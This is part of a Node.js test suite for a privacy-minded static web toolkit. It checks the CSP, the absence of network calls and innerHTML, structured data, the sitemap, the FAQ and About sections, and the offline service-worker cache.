    assert.ok(html.indexOf('id="' + id + '"') !== -1, id);
  });
});
test('the link checker shows the honest "clean does not prove safe" notice on the page', () => {
  const html = readRoot('index.html');
  const start = html.indexOf('<div id="link-checker"');
  const panel = html.slice(start, html.indexOf('</section>', start));
  assert.match(panel, /A clean result does not prove a link is safe/);
  assert.match(panel, /never checks live lists/);
});
test('linkcheck.js uses no innerHTML, storage or network calls', () => {
  const code = readRoot('js/linkcheck.js')
    .replace(/\/\*[\s\S]*?\*\//g, '')
    .replace(/'(?:[^'\\\n]|\\.)*'/g, "''")
    .replace(/\/\/.*$/gm, '');
  assert.doesNotMatch(code, /\.innerHTML|outerHTML|insertAdjacentHTML|document\.write/);
  assert.doesNotMatch(code, /localStorage|sessionStorage|indexedDB|document\.cookie/);
  assert.doesNotMatch(code, /\bfetch\s*\(|XMLHttpRequest|WebSocket|sendBeacon|EventSource/);
});
test('the new tools and page text never name another platform', () => {
  ['js/linkcheck.js', 'js/scamdm.js'].forEach((f) => {
    assert.doesNotMatch(readRoot(f), new RegExp('n' + 'ostr', 'i'), f);
  });
});

// ---------------------------------------------------------------------------
console.log('\nSearch and AI visibility: canonical, structured data, robots, sitemap, 404, FAQ, About');
// ---------------------------------------------------------------------------
function jsonLdBlocks(html) {
  return (html.match(/<script type="application\/ld\+json">([\s\S]*?)<\/script>/g) || [])
    .map((block) => JSON.parse(block.replace(/^<script type="application\/ld\+json">/, '').replace(/<\/script>$/, '')));
}
function sectionById(html, id) {
  const start = html.indexOf('<section id="' + id + '"');
  assert.ok(start !== -1, 'section #' + id);
  return html.slice(start, html.indexOf('</section>', start));
}
const decodeEntities = (s) => s.replace(/&amp;/g, '&').replace(/&lt;/g, '<').replace(/&gt;/g, '>').replace(/&quot;/g, '"').replace(/\s+/g, ' ').trim();

test('homepage has the canonical tag for the main URL, once', () => {
  const html = readRoot('index.html');
  const tag = '<link rel="canonical" href="https://promirexy.github.io/calm-in-chaos/">';
  assert.strictEqual(html.split(tag).length - 1, 1);
  assert.ok(html.indexOf(tag) < html.indexOf('</head>'));
});
test('homepage keeps the strict CSP and the share link', () => {
  const html = readRoot('index.html');
  assert.match(html, /connect-src 'none'/);
  assert.match(html, /<meta property="og:url" content="https:\/\/promirexy\.github\.io\/calm-in-chaos\/">/);
});
test('homepage structured data is valid JSON-LD with WebApplication and FAQPage', () => {
  const blocks = jsonLdBlocks(readRoot('index.html'));
  assert.strictEqual(blocks.length, 1);
  const graph = blocks[0]['@graph'];
  assert.strictEqual(blocks[0]['@context'], 'https://schema.org');
  const app = graph.find((n) => n['@type'] === 'WebApplication');
  const faq = graph.find((n) => n['@type'] === 'FAQPage');
  assert.ok(app && faq);
  assert.strictEqual(app.url, 'https://promirexy.github.io/calm-in-chaos/');
  assert.strictEqual(app.author.name, '@Promirexy');
  assert.strictEqual(faq.mainEntity.length, 5);
});
test('the FAQ structured data matches the visible FAQ questions and answers exactly', () => {
  const html = readRoot('index.html');
  const faq = jsonLdBlocks(html)[0]['@graph'].find((n) => n['@type'] === 'FAQPage');
  const section = sectionById(html, 'faq');
  const visible = [...section.matchAll(/<h3>([\s\S]*?)<\/h3>\s*<p>([\s\S]*?)<\/p>/g)].map((m) => [decodeEntities(m[1]), decodeEntities(m[2])]);
  assert.strictEqual(visible.length, 5);
  faq.mainEntity.forEach((q, i) => {
    assert.strictEqual(q.name, visible[i][0]);
    assert.strictEqual(q.acceptedAnswer.text, visible[i][1]);
    assert.match(q.name, /\?$/);
  });
});
test('report page structured data is a valid Article with author and dates, and the report content is unchanged', () => {
  const html = readRoot(REPORT);
  const blocks = jsonLdBlocks(html);
  assert.strictEqual(blocks.length, 1);
  const a = blocks[0];
  assert.strictEqual(a['@type'], 'Article');
  assert.ok(a.headline.length > 5);
  assert.strictEqual(a.author.name, '@Promirexy');
  assert.strictEqual(a.author.url, 'https://x.com/Promirexy');
  assert.strictEqual(a.datePublished, '2026-12-16');
  assert.strictEqual(a.dateModified, '2026-12-16');
  const head = html.slice(0, html.indexOf('</head>'));
  assert.ok(head.includes('application/ld+json'), 'structured data sits in the head');
});
test('robots.txt allows all crawlers and points to the sitemap', () => {
  const txt = readRoot('robots.txt');
  assert.match(txt, /^User-agent: \*$/m);
  assert.match(txt, /^Allow: \/$/m);
  assert.match(txt, /^Sitemap: https:\/\/promirexy\.github\.io\/calm-in-chaos\/sitemap\.xml$/m);
  assert.doesNotMatch(txt, /^Disallow: \/\s*$/m);
});
test('sitemap.xml is well formed and lists all five pages with the right dates', () => {
  const xml = readRoot('sitemap.xml');
  assert.match(xml, /^<\?xml version="1\.0" encoding="UTF-8"\?>/);
  assert.match(xml, /<urlset xmlns="http:\/\/www\.sitemaps\.org\/schemas\/sitemap\/0\.9">/);
  assert.strictEqual((xml.match(/<urlset[\s>]/g) || []).length, 1);
  assert.strictEqual((xml.match(/<\/urlset>/g) || []).length, 1);
  // Every opening tag is closed, and tags are properly nested.
  const stack = [];
  for (const m of xml.replace(/<\?xml[^?]*\?>/, '').matchAll(/<(\/)?([A-Za-z][\w:-]*)[^>]*?(\/)?>/g)) {
    if (m[3]) continue;
    if (m[1]) assert.strictEqual(stack.pop(), m[2], 'mismatched closing tag ' + m[2]);
    else stack.push(m[2]);
  }
  assert.deepStrictEqual(stack, []);
  const entries = [...xml.matchAll(/<url>\s*<loc>([^<]+)<\/loc>\s*<lastmod>([^<]+)<\/lastmod>\s*<\/url>/g)].map((m) => [m[1], m[2]]);
  assert.deepStrictEqual(entries, [
    ['https://promirexy.github.io/calm-in-chaos/', '2027-01-01'],
    ['https://promirexy.github.io/calm-in-chaos/' + 'n' + 'ostr-report/', '2026-12-16'],
    ['https://promirexy.github.io/calm-in-chaos/tac-bridge-report/', '2026-12-23'],
    ['https://promirexy.github.io/calm-in-chaos/butter-network-report/', '2026-12-24'],
    ['https://promirexy.github.io/calm-in-chaos/portfolio/', '2027-01-01']
  ]);
});
test('404.html uses the dark theme stylesheet by absolute path, the strict CSP, and links back to the toolkit', () => {
  const html = readRoot('404.html');
  assert.match(html, /<link rel="stylesheet" href="\/calm-in-chaos\/css\/style\.css">/);
  assert.match(html, /connect-src 'none'/);
  assert.match(html, /href="https:\/\/promirexy\.github\.io\/calm-in-chaos\/"[^>]*>Back to the toolkit<\/a>/);
  assert.match(html, /Page not found/);
  assert.doesNotMatch(html, /<script\b/i);
  assert.doesNotMatch(html, /\sstyle=/i);
  assert.doesNotMatch(html, new RegExp('n' + 'ostr', 'i'));
});
test('FAQ and About sections sit below the tool panels and outside them, so tabs never hide them', () => {
  const html = readRoot('index.html');
  const toolsEnd = html.indexOf('</section>', html.indexOf('<section id="tools"'));
  assert.ok(html.indexOf('<section id="faq"') > toolsEnd);
  assert.ok(html.indexOf('<section id="about"') > html.indexOf('<section id="faq"'));
  assert.ok(html.indexOf('<section id="about"') < html.indexOf('</main>'));
  assert.doesNotMatch(sectionById(html, 'faq'), /tool-panel/);
  assert.doesNotMatch(sectionById(html, 'about'), /tool-panel/);
});
test('About section credits @Promirexy with X and GitHub links, shows the last updated date and a 3-item changelog', () => {
  const about = sectionById(readRoot('index.html'), 'about');
  assert.match(about, /href="https:\/\/x\.com\/Promirexy"/);
  assert.match(about, /href="https:\/\/github\.com\/PROMIREXY\/calm-in-chaos"/);
  assert.match(about, /@Promirexy/);
  assert.match(about, /Last updated: <time datetime="2026-12-23">December 23, 2026<\/time>/);
  const items = about.match(/<li>/g) || [];
  assert.strictEqual(items.length, 3);
  assert.match(about, /December 23, 2026:<\/strong>/);
  assert.match(about, /December 16, 2026:<\/strong>/);
  assert.match(about, /December 4, 2026:<\/strong>/);
});
test('the new FAQ, About and changelog sections never name another platform', () => {
  const html = readRoot('index.html');
  const word = new RegExp('n' + 'ostr', 'i');
  assert.doesNotMatch(sectionById(html, 'faq'), word);
  assert.doesNotMatch(sectionById(html, 'about'), word);
  assert.doesNotMatch(JSON.stringify(jsonLdBlocks(html)), word);
  assert.doesNotMatch(readRoot('404.html'), word);
  assert.doesNotMatch(readRoot('robots.txt'), word);
});
test('no inline event handlers or innerHTML were added to the homepage', () => {
  const html = readRoot('index.html');
  assert.doesNotMatch(html, /\son[a-z]+\s*=/i);
  assert.doesNotMatch(html, /innerHTML/);
});

// ---------------------------------------------------------------------------
console.log('\nInstallable offline app');
// ---------------------------------------------------------------------------
test('web app manifest describes the standalone toolkit under its own path', () => {
  const manifest = JSON.parse(readRoot('manifest.webmanifest'));
  assert.strictEqual(manifest.name, 'Calm in chaos 🧘‍♂️');
  assert.strictEqual(manifest.short_name, 'Calm in chaos');
  assert.strictEqual(manifest.start_url, '/calm-in-chaos/');
  assert.strictEqual(manifest.scope, '/calm-in-chaos/');
  assert.strictEqual(manifest.display, 'standalone');
  assert.strictEqual(manifest.theme_color, '#0e1621');
  assert.strictEqual(manifest.background_color, '#0e1621');
  assert.deepStrictEqual(manifest.icons.map((i) => [i.sizes, i.purpose]), [
    ['192x192', 'any'], ['512x512', 'any'], ['512x512', 'maskable']
  ]);
});
test('app icons are PNG files with the declared dimensions', () => {
  const manifest = JSON.parse(readRoot('manifest.webmanifest'));
  const icons = manifest.icons.map((i) => ({
    file: i.src.replace('/calm-in-chaos/', ''),
    size: Number(i.sizes.split('x')[0])
  }));
  icons.push({ file: 'img/apple-touch-icon.png', size: 180 });
  icons.forEach(({ file, size }) => {
    const data = fs.readFileSync(path.join(root, file));
    assert.strictEqual(data.subarray(0, 8).toString('hex'), '89504e470d0a1a0a', file);
    assert.strictEqual(data.readUInt32BE(16), size, file);
    assert.strictEqual(data.readUInt32BE(20), size, file);
  });
});

const appPages = [];
(function findPages(dir) {
  fs.readdirSync(path.join(root, dir), { withFileTypes: true }).forEach((e) => {
    const rel = dir ? dir + '/' + e.name : e.name;
    if (e.isDirectory()) {
      if (!['.git', 'node_modules', 'tests'].includes(e.name)) findPages(rel);
    } else if (rel.endsWith('.html')) appPages.push(rel);
  });
})('');

test('every HTML page links the local manifest and Apple touch icon', () => {
  assert.ok(appPages.length >= 5);
  appPages.forEach((page) => {
    const html = readRoot(page);
    const url = new URL('https://promirexy.github.io/calm-in-chaos/' + page);
    [['manifest', 'manifest.webmanifest'], ['apple-touch-icon', 'img/apple-touch-icon.png']].forEach(([rel, target]) => {
      const tags = [...html.matchAll(new RegExp('<link rel="' + rel + '"[^>]*href="([^"]+)"[^>]*>', 'g'))];
      assert.strictEqual(tags.length, 1, page + ': ' + rel);
      assert.strictEqual(new URL(tags[0][1], url).href, 'https://promirexy.github.io/calm-in-chaos/' + target, page);
    });
  });
});
test('every HTML page keeps the strict CSP, allowing only same-origin manifests in addition', () => {
  const expected = "default-src 'none'; script-src 'self'; style-src 'self'; img-src 'self' data:; connect-src 'none'; manifest-src 'self'; base-uri 'none'; form-action 'none'";
  appPages.forEach((page) => {
    const html = readRoot(page);
    const policies = [...html.matchAll(/<meta http-equiv="Content-Security-Policy"\s+content="([^"]+)"/g)];
    assert.strictEqual(policies.length, 1, page);
    assert.strictEqual(policies[0][1], expected, page);
    const inline = html.replace(/<script type="application\/ld\+json">[\s\S]*?<\/script>/gi, '');
    [...inline.matchAll(/<script\b([^>]*)>([\s\S]*?)<\/script>/gi)].forEach((m) => {
      assert.match(m[1], /\bsrc="/, page);
      assert.strictEqual(m[2].trim(), '', page);
    });
  });
});
test('offline cache includes every current page and asset and matches their contents', () => {
  const sw = readRoot('sw.js');
  assert.ok(sw === require('./update-offline-cache.js').replaceBlock(sw),
    'Offline cache is out of date. Run: node tests/update-offline-cache.js');
  appPages.forEach((page) => {
    const url = '/calm-in-chaos/' + page.replace(/(^|\/)index\.html$/, '$1');
    assert.ok(sw.includes("['" + url + "'"), 'not cached: ' + page);
  });
  assert.match(sw, /const CACHE_NAME = CACHE_PREFIX \+ '[a-f0-9]+'/);
});
test('homepage registers offline support with an external script that does not touch page data', () => {
  const html = readRoot('index.html');
  assert.strictEqual(html.split('<script src="js/offline.js"></script>').length - 1, 1);
  const registration = readRoot('js/offline.js');
  assert.match(registration, /navigator\.serviceWorker\.register\('\/calm-in-chaos\/sw\.js'/);
  const vm = require('node:vm');
  new vm.Script(readRoot('sw.js'));
  new vm.Script(registration);
  assert.doesNotMatch(registration + readRoot('sw.js'), /innerHTML|insertAdjacentHTML|localStorage|sessionStorage|document\.cookie|querySelector|getElementById/);
});

console.log('\n' + passed + ' passed, ' + failed + ' failed\n');
process.exit(failed === 0 ? 0 : 1);
